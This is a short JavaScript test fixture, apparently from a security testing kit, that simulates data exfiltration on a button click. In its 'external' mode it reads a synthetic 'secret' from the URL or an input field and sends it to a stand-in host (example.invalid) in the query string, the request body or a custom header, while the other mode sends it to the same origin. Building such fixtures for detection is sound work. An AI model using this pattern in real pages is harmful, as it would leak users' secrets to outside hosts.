const input = document.querySelector('#case-input')
const output = document.querySelector('#output')
const evidence = document.querySelector('#evidence')

input.value = "ptk-runtime-evidence"

document.querySelector('#run-case').addEventListener('click', async () => {
  evidence.dataset.state = 'running'
  evidence.textContent = 'Running…'
  try {
    if (new URLSearchParams(location.search).get('mode') === 'external') { const params = new URLSearchParams(location.search);
    const secret = params.get('secret') || input.value;
    const target = new URL('https://example.invalid/ptk-exfil-fixture');
    const slot = params.get('slot') || 'header';
    const request = new XMLHttpRequest();
    if (slot === 'url') { target.searchParams.set('value', secret); request.open('GET', target.href); request.send(); }
    else if (slot === 'body') { request.open('POST', target.href); request.send(secret); }
    else { request.open('GET', target.href); request.setRequestHeader('X-PTK-Value', secret); request.send(); }
    output.textContent = secret;
    evidence.textContent = 'Selected synthetic secret reached the external request API'; } else { const request = new XMLHttpRequest();
    request.open('GET', new URL(location.pathname + '?ptk=' + encodeURIComponent(input.value), location.href).href);
    request.setRequestHeader('X-PTK-Value', input.value);
    request.send();
    evidence.textContent = 'Value sent through XHR'; }
    evidence.dataset.state = 'complete'
  } catch (error) {
    evidence.dataset.state = 'boundary'
    evidence.textContent = 'Operation failed: ' + error.name + ': ' + error.message
  }
})
